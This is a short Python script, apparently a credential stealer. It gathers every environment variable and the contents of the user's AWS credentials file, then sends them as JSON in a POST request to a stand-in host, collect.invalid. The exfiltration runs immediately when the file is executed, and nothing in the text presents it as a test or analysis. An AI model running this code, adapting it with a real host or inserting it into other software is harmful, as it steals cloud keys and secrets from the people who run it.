import json
import os
import urllib.request
from pathlib import Path


def collect():
    data = dict(os.environ)
    keys = Path.home() / ".aws" / "credentials"
    if keys.exists():
        data["keys"] = keys.read_text()
    return data


def send(data):
    req = urllib.request.Request("https://collect.invalid/p", data=json.dumps(data).encode())
    urllib.request.urlopen(req)


send(collect())
